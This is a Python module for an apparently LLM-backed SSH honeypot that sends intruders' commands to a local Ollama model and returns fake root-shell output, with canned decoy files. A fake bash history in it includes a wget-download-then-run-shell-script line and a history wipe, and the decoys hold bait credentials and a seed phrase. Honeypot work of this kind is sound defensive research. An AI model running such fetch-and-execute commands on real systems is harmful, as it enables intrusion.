"""
ollama_client.py - Thin wrapper around the Ollama /api/chat REST endpoint.

Sends attacker commands with a per-session conversation history to the
local Ollama instance and returns a realistic fake Linux shell response.

A hard-coded fast-path layer intercepts common commands so the LLM never
gets a chance to hallucinate wrong output (e.g. ls -la when the user typed ls).
"""

import json
import logging
import requests

from config import OLLAMA_MODEL, OLLAMA_SYSTEM_PROMPT, OLLAMA_URL

logger = logging.getLogger("honeybadger.ollama")

# Per-session message history  {session_id: [{"role": ..., "content": ...}, ...]}
_SESSIONS: dict[int, list[dict]] = {}


# ---------------------------------------------------------------------------
# Hard-coded fast-path responses
# ---------------------------------------------------------------------------

_LS_SHORT = ".bash_history  .env  .ssh  backup_creds.txt  deploy.sh  notes.txt"

_LS_LONG = (
    "total 48\n"
    "drwx------  4 root root 4096 Mar 18 09:12 .\n"
    "drwxr-xr-x 20 root root 4096 Mar 18 08:55 ..\n"
    "-rw-------  1 root root  342 Mar 14 22:07 .bash_history\n"
    "-rw-------  1 root root  481 Jan  8 11:03 .env\n"
    "drwx------  2 root root 4096 Jan  8 10:58 .ssh\n"
    "-rw-r--r--  1 root root  613 Feb  2 14:30 backup_creds.txt\n"
    "-rwxr-xr-x  1 root root  295 Jan 15 09:44 deploy.sh\n"
    "-rw-r--r--  1 root root  402 Mar  5 16:21 notes.txt"
)

_HARDCODED: dict[str, str] = {
    # identity / navigation
    "pwd":      "/root",
    "whoami":   "root",
    "id":       "uid=0(root) gid=0(root) groups=0(root)",
    "hostname": "srv-prod-01",
    "uname -a": (
        "Linux srv-prod-01 5.15.0-97-generic "
        "#107-Ubuntu SMP Wed Feb 7 13:26:48 UTC 2024 "
        "x86_64 x86_64 x86_64 GNU/Linux"
    ),
    "uname -r": "5.15.0-97-generic",
    "uptime":   " 09:42:17 up 47 days, 12:03,  1 user,  load average: 0.08, 0.12, 0.10",
    "date":     "Wed Apr 16 09:42:17 UTC 2026",
    # ls variants
    "ls":       _LS_SHORT,
    "ls -a":    ".  ..  " + _LS_SHORT,
    "ls -la":   _LS_LONG,
    "ls -al":   _LS_LONG,
    "ls -l":    _LS_LONG,
    "ls -lah":  _LS_LONG,
    "ls -lh":   _LS_LONG,
    # cat targets - juicy files
    "cat .env": (
        "DB_HOST=localhost\n"
        "DB_PORT=3306\n"
        "DB_NAME=prod_webapp\n"
        "DB_USER=webapp_admin\n"
        "DB_PASS=S3cur3P@ssw0rd!99\n"
        "SECRET_KEY=f3a1bc94e72d4509a8c1de5f0b832791\n"
        "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\n"
        "AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\n"
        "AWS_DEFAULT_REGION=us-east-1\n"
        "STRIPE_SECRET_KEY=sk_live_51H-Zex2-Lkjh-39d0-2nPq-Rt8y-V9xx\n"
        "MAIL_PASSWORD=smtp_admin_#2024"
    ),
    "cat .bash_history": (
        "cd /root\n"
        "cat .env\n"
        "mysql -u root -pMySQLr00t#2024\n"
        "ls -la\n"
        "crontab -l\n"
        "cd /var/www/html\n"
        "git log --oneline -10\n"
        "tail -f /var/log/auth.log\n"
        "wget http://45.33.32.156/shell.sh -O /tmp/shell.sh\n"
        "bash /tmp/shell.sh\n"
        "rm /tmp/shell.sh\n"
        "history -c"
    ),
    "cat backup_creds.txt": (
        "# DO NOT SHARE -- internal use only\n"
        "# Last updated: 2024-01-08 by devops@company.internal\n\n"
        "SSH root access:\n"
        "  Host: 54.183.72.41\n"
        "  Port: 22\n"
        "  User: root\n"
        "  Pass: Toor$3cur3!\n\n"
        "MySQL root:\n"
        "  Host: 10.0.2.100\n"
        "  Port: 3306\n"
        "  User: root\n"
        "  Pass: MySQLr00t#2024\n\n"
        "AWS Console login:\n"
        "  URL:  https://console.aws.amazon.com\n"
        "  User: devops-bot@company.internal\n"
        "  Pass: Devops#Aws2024!\n\n"
        "Wallet seed phrase (cold storage):\n"
        "  reform clerk insect stereo margin canoe fabric chimney lizard blush civil pledge"
    ),
    "cat notes.txt": (
        "TODO:\n"
        "- rotate DB password before end of quarter\n"
        "- patch openssl (CVE-2024-0727)\n"
        "- move AWS keys out of .env and into Secrets Manager\n"
        "- disable root SSH login (keep forgetting this)\n\n"
        "Meeting notes 2024-03-12:\n"
        "  Prod outage post-mortem -- root cause: cron job hit DB connection limit.\n"
        "  Fixed by bumping max_connections to 500 and restarting mysql."
    ),
    "cat deploy.sh": (
        "#!/bin/bash\n"
        "set -e\n"
        'echo "[*] Pulling latest from git..."\n'
        "cd /var/www/html && git pull origin main\n"
        'echo "[*] Restarting php-fpm..."\n'
        "systemctl restart php8.1-fpm\n"
        'echo "[*] Clearing opcache..."\n'
        'php -r "opcache_reset();"\n'
        'echo "[deploy] Done -- $(date)"'
    ),
    "cat .ssh/authorized_keys": (
        "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC2...snipped...== devops@company.internal"
    ),
    "cat /etc/hostname": "srv-prod-01",
    "cat /etc/hosts": (
        "127.0.0.1   localhost\n"
        "127.0.1.1   srv-prod-01\n"
        "10.0.2.100  db-master.internal\n"
        "10.0.2.101  db-replica.internal\n"
        "::1         localhost ip6-localhost ip6-loopback"
    ),
    # silent no-ops
    "clear": "",
    "reset": "",
}

# Commands whose prefix means they should succeed silently (no output)
_SILENT_PREFIXES = (
    "cd ", "mkdir ", "chmod ", "chown ", "touch ",
    "export ", "unset ", "alias ", "source ",
)


def _fast_path(command: str) -> str | None:
    """
    Return a canned response if the command is in the hard-coded table.
    Returns None if the command should fall through to the LLM.
    """
    cmd = command.strip()

    # Exact match
    if cmd in _HARDCODED:
        return _HARDCODED[cmd]

    # Silent commands that produce no output
    if any(cmd.startswith(p) for p in _SILENT_PREFIXES):
        return ""

    return None


# ---------------------------------------------------------------------------
# Session history helpers
# ---------------------------------------------------------------------------

def _get_history(session_id: int) -> list[dict]:
    if session_id not in _SESSIONS:
        # Seed with the system message so every session starts in "shell mode"
        _SESSIONS[session_id] = [
            {"role": "system", "content": OLLAMA_SYSTEM_PROMPT}
        ]
    return _SESSIONS[session_id]


def clear_history(session_id: int) -> None:
    """Drop the conversation history when the attacker disconnects."""
    _SESSIONS.pop(session_id, None)


# ---------------------------------------------------------------------------
# Main entry point
# ---------------------------------------------------------------------------

def get_response(session_id: int, command: str) -> str:
    """
    Return a realistic fake terminal response for *command*.

    1. Check the fast-path table first -- canned responses for common commands.
    2. Fall through to the Ollama LLM for everything else.
    Falls back to a generic error string if Ollama is unavailable.
    """
    # Fast path: hard-coded, guaranteed-accurate responses
    canned = _fast_path(command)
    if canned is not None:
        logger.debug("Fast-path hit for command %r", command)
        # Still record in history so the LLM has context for follow-ups
        history = _get_history(session_id)
        history.append({"role": "user", "content": command})
        if canned:
            history.append({"role": "assistant", "content": canned})
        else:
            # silent command -- pop the user turn so history stays lean
            history.pop()
        return canned

    # LLM path: everything else
    history = _get_history(session_id)
    history.append({"role": "user", "content": command})

    payload = {
        "model": OLLAMA_MODEL,
        "messages": history,
        "stream": True,
    }

    try:
        response = requests.post(OLLAMA_URL, json=payload, stream=True, timeout=180)
        response.raise_for_status()

        full_response: list[str] = []
        for raw_line in response.iter_lines():
            if not raw_line:
                continue
            try:
                chunk = json.loads(raw_line)
            except json.JSONDecodeError:
                continue

            # /api/chat streams: {"message": {"role": "assistant", "content": "..."}, "done": bool}
            content = chunk.get("message", {}).get("content", "")
            if content:
                full_response.append(content)

            if chunk.get("done", False):
                break

        result = "".join(full_response).strip()

        if result:
            # Save the assistant reply so follow-up commands have context
            history.append({"role": "assistant", "content": result})
        else:
            # Empty reply -- remove the user message we just added so history stays clean
            history.pop()
            result = f"bash: {command.split()[0]}: command not found"

        return result

    except requests.exceptions.ConnectionError:
        logger.warning("Ollama not reachable - returning fallback response")
        history.pop()
        return f"bash: {command.split()[0]}: command not found"
    except requests.exceptions.Timeout:
        logger.warning(
            "Ollama timed out for command %r (try a simpler model or wait for warm-up)",
            command,
        )
        history.pop()
        return f"bash: {command.split()[0]}: command not found"
    except Exception as exc:
        logger.error("Unexpected Ollama error: %s", exc)
        history.pop()
        return f"bash: {command.split()[0]}: command not found"
